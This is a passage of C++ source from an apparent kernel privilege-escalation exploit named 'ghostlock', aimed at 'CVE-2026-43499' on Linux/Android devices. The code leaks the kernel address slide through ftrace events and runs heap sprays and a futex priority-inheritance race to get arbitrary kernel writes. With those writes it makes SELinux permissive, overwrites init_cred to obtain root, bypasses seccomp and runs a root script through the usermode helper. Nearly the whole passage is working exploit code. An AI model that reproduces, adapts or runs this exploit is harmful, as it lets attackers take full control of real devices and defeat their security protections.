            }
            /* The enable_event trigger clears the target's soft-disable bit
             * only when its own rss_stat event fires.  timer_create() only
             * allocates kernel slab objects, so an idle process may generate
             * no rss_stat event at all; fault a small anonymous mapping while
             * tracing is on, then discard the priming records. */
            if (trace_slide_tracing_on(1) != 0) {
                pr_warning("trace slide: tracing_on=1 (prime) failed errno=%d\n",
                           errno);
                (void) trace_slide_disable_event(kDisableEvent);
                return StageResult::Failed;
            }
            if (trace_slide_prime_event() != 0) {
                pr_warning("trace slide: rss_stat prime failed errno=%d\n",
                           errno);
                (void) trace_slide_tracing_on(0);
                (void) trace_slide_disable_event(kDisableEvent);
                return StageResult::Failed;
            }
            if (trace_slide_tracing_on(0) != 0) {
                pr_warning("trace slide: tracing_on=0 (prime) failed errno=%d\n",
                           errno);
            }
            if (trace_slide_clear() != 0) {
                pr_warning("trace slide: trace clear after prime failed errno=%d\n",
                           errno);
            }
            const int d0 = sched_getcpu();
            trace_slide_drain_cpu(d0);
            if (trace_slide_tracing_on(1) != 0) {
                pr_warning("trace slide: tracing_on=1 failed errno=%d\n", errno);
                (void) trace_slide_disable_event(kDisableEvent);
                return StageResult::Failed;
            }
            constexpr int kBurst = 512;
            const int made = trace_slide_timer_burst(kBurst);
            usleep(3000);
            const int d1 = sched_getcpu();
            if (trace_slide_tracing_on(0) != 0) {
                pr_warning("trace slide: tracing_on=0 (stop) failed errno=%d\n",
                           errno);
            }
            constexpr size_t kRawCap = 32u << 20;
            constexpr size_t kFirstCap = 24u << 20;
            std::vector<unsigned char> raw(kRawCap);
            long n = trace_slide_read_cpu(d0, raw.data(), kFirstCap);
            if (n < 0) n = 0;
            if (d1 != d0 && static_cast<size_t>(n) < kRawCap) {
                const long n2 = trace_slide_read_cpu(
                        d1, raw.data() + static_cast<size_t>(n),
                        kRawCap - static_cast<size_t>(n));
                if (n2 > 0) n += n2;
            }
            (void) trace_slide_disable_event(kDisableEvent);
            if (n <= 0) {
                pr_warning("trace slide: trace empty (made=%d d0=%d d1=%d)\n",
                           made, d0, d1);
                return StageResult::Failed;
            }
            struct timer_slide_bucket buckets[TIMER_SLIDE_MAX_BUCKETS] = {};
            int nb = 0, overflow = 0;
            (void) trace_slide_scan_sites(
                    raw.data(), static_cast<size_t>(n),
                    static_cast<int>(getpid()),
                    static_cast<uint64_t>(static_site), nullptr, 0, 1,
                    buckets, TIMER_SLIDE_MAX_BUCKETS, &nb, &overflow);
            unsigned long long slide = 0;
            int win = 0, second = 0;
            const enum timer_slide_result picked = timer_slide_pick_allow_zero(
                    static_cast<uint64_t>(static_site), made, buckets, nb,
                    overflow, &slide, &win, &second);
            if (picked != TIMER_SLIDE_OK) {
                pr_warning("trace slide: vote failed reason=%s buckets=%d "
                           "made=%d\n",
                           timer_slide_result_name(picked), nb, made);
                for (int k = 0; k < nb; k++) {
                    pr_warning("trace slide: bucket[%d] site=0x%llx count=%d\n",
                               k,
                               static_cast<unsigned long long>(buckets[k].site),
                               buckets[k].count);
                }
                return StageResult::Failed;
            }
            if (slide > std::numeric_limits<uint64_t>::max() -
                                 static_cast<uint64_t>(static_site)) {
                pr_warning("trace slide: winning site overflows\n");
                return StageResult::Failed;
            }
            const uint64_t site = static_cast<uint64_t>(static_site) + slide;
            uint64_t text_slide = 0, phys_slide = 0;
            if (trace_slide_compute(
                        site, static_cast<uint64_t>(link_base), leak->offset,
                        session.addresses.phys_load(), &text_slide,
                        &phys_slide) != 0) {
                pr_warning("trace slide: computed slide fails the invariant "
                           "site=0x%llx\n",
                           static_cast<unsigned long long>(site));
                return StageResult::Failed;
            }
            session.addresses.set_runtime_slide(phys_slide, text_slide);
            pr_info("trace slide: kind=kmem_timer_create site=0x%llx count=%d "
                    "slide=0x%llx phys=0x%llx\n",
                    static_cast<unsigned long long>(site), win,
                    static_cast<unsigned long long>(text_slide),
                    static_cast<unsigned long long>(phys_slide));
            pr_info("trace slide: committed init_cred image=0x%016zx "
                    "alias=0x%016zx\n",
                    static_cast<size_t>(session.addresses.init_cred_image_addr()),
                    static_cast<size_t>(session.addresses.data_alias(
                            session.addresses.init_cred_image_addr())));
            return StageResult::Continue;
        }
    } // namespace

    /* Stage: process setup and profile installation. */
    StageResult Cve2026_43499Policy::run_setup(ExploitSession &session,
                                               const profile::kernel_offsets &decoded,
                                               const char *debug_dir) {
        session.heap.init();
        support::disable_rseq_for_thread();
        kernel::set_unbuffer();
        signal(SIGPIPE, SIG_IGN);
        kernel::set_limit();
        route::reserve_standard_io();
        if (config::runtime_config_snapshot().init() != 0) {
            pr_error("runtime configuration failed errno=%d\n", errno);
            throw FatalError{};
        }
        if (debug_dir && debug_dir[0])
            config::runtime_config_snapshot().debug_dir = debug_dir;
        if (!session.profile.loaded())
            attack::install_profile(decoded);
        /* Page-free Stage 3: the mode is a per-run constant (policy ∧ scratch ∧
         * anchor). Log it once, with the first missing conjunct when it is off,
         * so an arm's identity is in the store rather than inferred from the
         * absence of spray lines. */
        pr_info("page_free=%d reason=%s\n",
                support::page_free_run() ? 1 : 0, support::page_free_reason());
        attack::write_root_script();

        attack::apply_iomem_cache();
        support::log_startup_context();
        support::init_p0_profile();
        /* The carrier placement (support/cpu_facts.h, support/cpu_alloc.h): one
         * census per process, before the main pin. The plan replaces the
         * recommended pair for every native route; the main (and the owner it
         * creates) is the driver. With only two stable CPUs the driver shares
         * the consumer; the waiter is never shared. */
        {
            struct cpu_fact facts[CPU_ALLOC_MAX_CPUS];
            struct cpu_carrier_plan layout{};
            (void) cpu_facts_gather(facts, CPU_ALLOC_MAX_CPUS,
                                    CPU_FACTS_ALLOWED_PROBE,
                                    CPU_FACTS_CENSUS_ROUNDS,
                                    CPU_FACTS_CENSUS_GAP_US);
            for (int i = 0; i < CPU_ALLOC_MAX_CPUS; i++) {
                const struct cpu_fact *f = &facts[i];
                pr_info("carrier layout: cpu%d %s freq=%lu cls=S%d probes=%d "
                        "refusals=%d ctl=%d/%d/%d/%d/%d/%d samples=%d changed=%d%s\n",
                        f->cpu, f->allowed ? "allowed" : "denied", f->freq,
                        cpu_alloc_class(f), f->probes, f->refusals, f->ctl_present,
                        f->ctl_enable, f->ctl_min, f->ctl_max, f->ctl_active,
                        f->ctl_need, f->ctl_samples, f->ctl_changed,
                        f->ctl_paused ? " paused" : "");
            }
            const int32_t layout_rc = cpu_alloc_carrier(facts, CPU_ALLOC_MAX_CPUS, &layout);
            if (layout_rc != CPU_ALLOC_OK) {
                pr_error("carrier layout: %s\n", cpu_alloc_status_name(layout_rc));
                session.layout_lost = true;
                return StageResult::Failed;
            }
            auto &cfg = config::runtime_config_snapshot();
            cfg.main_cpu = layout.waiter;
            cfg.consumer_cpu = layout.consumer;
            cfg.driver_cpu = layout.driver;
            pr_info("carrier layout: waiter=%d consumer=%d driver=%d%s\n",
                    layout.waiter, layout.consumer, layout.driver,
                    layout.driver == layout.consumer
                            ? " (driver shares the consumer)"
                            : "");
            const auto pinned =
                    cpu_affinity::pin_current_thread(static_cast<int>(layout.driver));
            if (!pinned.exact) {
                pr_error("carrier layout: driver cpu=%d refused errno=%d\n",
                         layout.driver, pinned.error);
                session.layout_lost = true;
                return StageResult::Failed;
            }
        }
        pr_info("main thread running on cpu=%d (driver)\n", sched_getcpu());

        /* Sampled with the main thread already pinned and immediately before the
         * clock starts: this is the machine state every attempt below runs in,
         * and on a remote device it is otherwise invisible. */
        support::log_environment("start");

        attack::timer_reset();
        attack::timer_mark("exploit start");
        return StageResult::Continue;
    }

    /* One route write: middleware resident fast path, else heap spray + PI race.
     * Shared statement order; the middleware policy decides the resident step. */
    template <class M>
    Status Cve2026_43499Policy::attack_write(ExploitSession &session,
                                             const memory::WriteRequest &request,
                                             const char *desc) {
        pr_info("=== %s === target=0x%016zx mode=%d leaf=%d\n", desc,
                request.target, static_cast<int32_t>(request.mode),
                !request.preserve_child);
        if (!attack::in_direct_map(request.target)) {
            pr_warning("  target is outside the direct map, not writing\n");
            return 0;
        }

        /* Both transports write := value through the erase left-only relink:
         * waiter words are {pc = value, right = 0, left = destination}, where the
         * destination is the target for the pointer layouts and target-1 for the
         * zero layout (kZeroWritePc in memory/payload_builder.h).
         *
         * Beware the trap that this comment used to state as fact: "the node is
         * RED so no color fixup runs" is false. The erase's own arm runs no color
         * fixup, but it does plant `left` in the lock's tree root whenever pc has
         * no parent pointer, and the walk then enqueues -- rb_insert_color() reads
         * *(left) & 1 and dereferences a NULL grandparent when that word is even.
         * A zero write must therefore carry an odd pc. */
        if (support::page_free_run()) {
            /* Page-free Stage 3: no spray, no leak, no page-acceptance gate.
             * The write layout is still derived from this request -- W1/W1p
             * carry the profile's scratch value, W2 carries init_cred, leaf
             * writes carry target - 8 -- so the route stamps unchanged. */
            attack::timer_mark("  page-free write start");
            if (!support::prepare_page_free_context(request)) {
                pr_warning("  page-free write context failed\n");
                return 0;
            }
            attack::timer_mark("  page-free write ready");
        } else if (support::prepared_page_armed() && session.heap.current.base) {
            /* The KDP stage prepared the carrier page itself and saved its
             * route state; do not spray again. */
            attack::timer_mark("  prepared page reused");
        } else {
            attack::timer_mark("  heap spray start");
            (session.heap.current.base) = support::prepare_good_kernel_page(request);
            if (!(session.heap.current.base)) {
                pr_warning("  heap spray failed\n");
                return 0;
            }
            attack::timer_mark("  heap spray done");
        }
        Status routed = route::middleware::run_middleware_route(session, request);

        attack::timer_mark("  PI route done");
        if (!routed) {
            pr_warning("  PI route did not produce a verified write\n");
        }

        return routed;
    }

    /* How long the parent waits for the parked child's route verdict. The walk
     * itself returns in well under a second (the pselect window is 200 ms); a
     * child that has not reported by then is left parked, never killed. */
    static constexpr int32_t kParkedWalkVerdictMs = 20000;

    template <class M>
    bool Cve2026_43499Policy::parked_write(ExploitSession &session,
                                           const memory::WriteRequest &request,
                                           const char *desc) {
        /* Lab lever (critical-window discipline): a shared page carries the
         * verdict, so neither process issues a syscall between the route's
         * release and the parent's next syscall (the verification open). The
         * pipe handshake's child write + parent poll/read is exactly the shape
         * the tcp route lost its write to (2026-11-28). Never set by the
         * product. */
        const bool shm_verdict = [] {
            const char *v = getenv("GHOSTLOCK_LAB_SHM_VERDICT");
            return v != nullptr && v[0] == '1';
        }();
        uint8_t *shm = nullptr;
        int verdict[2] = {-1, -1};
        if (shm_verdict) {
            void *p = mmap(nullptr, 4096, PROT_READ | PROT_WRITE,
                           MAP_SHARED | MAP_ANONYMOUS, -1, 0);
            if (p != MAP_FAILED) {
                shm = static_cast<uint8_t *>(p);
                shm[0] = 0;
            } else {
                pr_warning("parked walk: verdict mmap failed errno=%d; pipe\n",
                           errno);
            }
        }
        if (shm == nullptr && pipe(verdict) != 0) {
            pr_warning("parked walk: pipe failed errno=%d\n", errno);
            return false;
        }
        const pid_t child = fork();
        if (child < 0) {
            pr_warning("parked walk: fork failed errno=%d\n", errno);
            if (shm != nullptr) {
                (void) munmap(shm, 4096);
            } else {
                (void) close(verdict[0]);
                (void) close(verdict[1]);
            }
            return false;
        }
        if (child == 0) {
            if (shm == nullptr) (void) close(verdict[0]);
            /* Leave the app's session/process group: the parked child must
             * outlive this run, because the kernel's PI state still references
             * the waiter stamped into its kernel stack. */
            (void) setsid();
            /* Lab lever: a distinct comm lets the guest's kprobe filters
             * isolate this child (and its route threads) from the spray's
             * 272 ghostlock children. Diagnostic; never set by the product. */
            if (const char *v = getenv("GHOSTLOCK_LAB_PARK_COMM");
                v != nullptr && v[0] == '1') {
                (void) prctl(PR_SET_NAME, "glk-insert");
            }
            support::arm_parked_walk();
            pr_info("parked walk: pid=%d fires \"%s\"\n",
                    static_cast<int>(getpid()), desc);
            const bool ok =
                    Cve2026_43499Policy::attack_write<M>(session, request, desc);
            if (shm != nullptr) {
                /* Userspace store; the pause below is the only syscall after
                 * the route. */
                __atomic_store_n(&shm[0], ok ? 1U : 2U, __ATOMIC_RELEASE);
            } else {
                const uint8_t value = ok ? 1U : 0U;
                const ssize_t sent = write(verdict[1], &value, sizeof(value));
                (void) sent;
                (void) close(verdict[1]);
            }
            for (;;) pause();
        }
        bool ok = false;
        if (shm != nullptr) {
            /* The page is intentionally not unmapped: munmap before the
             * caller's verification open would be another syscall in the
             * window (lab run; 4 KiB). */
            uint32_t spins = 0;
            /* Lab-only budget: the route's pselect window is ~200 ms and the
             * earlier 2e8 iterations expired just before the child's verdict
             * (every device attempt logged "no verdict (spin)"). The loop is
             * pure userspace in the parent; no syscall enters the window. */
            constexpr uint32_t kShmVerdictSpins = 4294967295U;
            while (__atomic_load_n(&shm[0], __ATOMIC_ACQUIRE) == 0 &&
                   spins < kShmVerdictSpins) {
                ++spins;
                __asm__ volatile("" ::: "memory");
            }
            const uint8_t value = __atomic_load_n(&shm[0], __ATOMIC_ACQUIRE);
            ok = value == 1U;
            if (value == 0U) {
                pr_warning("parked walk: no verdict (spin); child pid=%d left "
                           "parked for \"%s\"\n", static_cast<int>(child), desc);
            } else if (!ok) {
                pr_warning("parked walk: child reported a miss for \"%s\"\n", desc);
            }
        } else {
            (void) close(verdict[1]);
            struct pollfd pfd{};
            pfd.fd = verdict[0];
            pfd.events = POLLIN;
            const int ready = poll(&pfd, 1, kParkedWalkVerdictMs);
            if (ready > 0) {
                uint8_t value = 0;
                const ssize_t got = read(verdict[0], &value, sizeof(value));
                ok = got == static_cast<ssize_t>(sizeof(value)) && value != 0;
                if (!ok) {
                    pr_warning("parked walk: child reported a miss for \"%s\"\n",
                               desc);
                }
            } else {
                pr_warning("parked walk: no verdict in %d ms; child pid=%d left "
                           "parked for \"%s\"\n",
                           kParkedWalkVerdictMs, static_cast<int>(child), desc);
            }
            (void) close(verdict[0]);
        }
        return ok;
    }

    template <class M>
    StageResult Cve2026_43499Policy::run(ExploitSession &session,
                                         const profile::kernel_offsets &decoded,
                                         const char *debug_dir,
                                         VictimChain &chain) {
        switch (run_setup(session, decoded, debug_dir)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::Continue:
                break;
        }
        switch (trace_slide_stage(session)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::Continue:
                break;
        }
        switch (w1<M>(session)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::Continue:
                break;
        }
        module_sig_stage<M>(session);

        /* Second way: W1 (SELinux permissive plus the middleware repair) is the
         * whole backend. Returning Done makes the pipeline stop with
         * DiagnosticStop and skip the frontend handoff; the app then runs the
         * DirtyFrag page-cache stage. Never reached by the normal route. */
        if (session.w1_only) {
            pr_success("W1-only: SELinux permissive; credential stages and handoff skipped\n");
            return StageResult::Done;
        }
        /* KDP profiles (and test profiles generated with --umh) take the
         * helper stage instead of W2+W3. The stage runs the root script through
         * the kernel's own usermode helper; there is no victim to hand off. */
        if (session.profile.has_umh()) {
            pr_info("umh stage: profile carries the KDP-safe facts; credential stages "
                    "skipped\n");
            return umh_stage<M>(session, chain);
        }

        /* Before the first root of this run: make the cred it points at
         * immortal. See cred_pin(). Best-effort on purpose -- a missed write is
         * the ordinary case every other stage retries, and aborting the run
         * because the *hardening* did not land would turn a degraded boot into a
         * certain failure. Measured on stock: failing the run here cost the
         * first run of a clean boot outright. */
        if (!cred_pin<M>(session)) {
            pr_warning("cred pin: not applied this run; the boot will stop rooting after "
                       "~4 successful roots (reboot to clear)\n");
        }

        /* W2+W3 as a retryable chain: a missed W3 write or probe can kill the
         * child, so respawn and redo. */
        attack::slab_drain();
        attack::timer_mark("pre-W2 drain");
        victim::w2_stage_context w2_context = {.pipes = session.victim};
        const uint32_t chain_rounds = g_exploit_session.profile.w3_chain_rounds();
        for (uint32_t round = 1; round <= chain_rounds; round++) {
            if (round > 1) park_retry_child(session, chain, round, chain_rounds);

            uintptr_t child_task = 0;
            const VictimRound rooted = w2<M>(session, chain, w2_context, child_task);
            if (rooted == VictimRound::Failed) return StageResult::Failed;
            if (rooted == VictimRound::Retry) continue;
            if (w3<M>(session, chain, w2_context, child_task)) break;
        }
        if (!chain.seccomp_ok) {
            pr_warning("W3 seccomp bypass failed after %u chain rounds; ksud late-load will likely stay blocked\n",
                       chain_rounds);
        }
        /* The frontend handoff step finishes the run. */
        return StageResult::Continue;
    }

    /* Explicit instantiations: the catalogued middleware policies. Callers only
     * include the header; the definitions stay in this unit. */
    template StageResult Cve2026_43499Policy::run<route::SelectPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, VictimChain &);
    template StageResult Cve2026_43499Policy::run<route::TcpPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, VictimChain &);
    template StageResult Cve2026_43499Policy::run<route::MulticastPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, VictimChain &);
    template StageResult Cve2026_43499Policy::run<route::SigreturnPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, VictimChain &);

    template Status Cve2026_43499Policy::attack_write<route::SelectPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
    template Status Cve2026_43499Policy::attack_write<route::TcpPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
    template Status Cve2026_43499Policy::attack_write<route::MulticastPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
    template Status Cve2026_43499Policy::attack_write<route::SigreturnPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
} // namespace ghostlock::session::backend
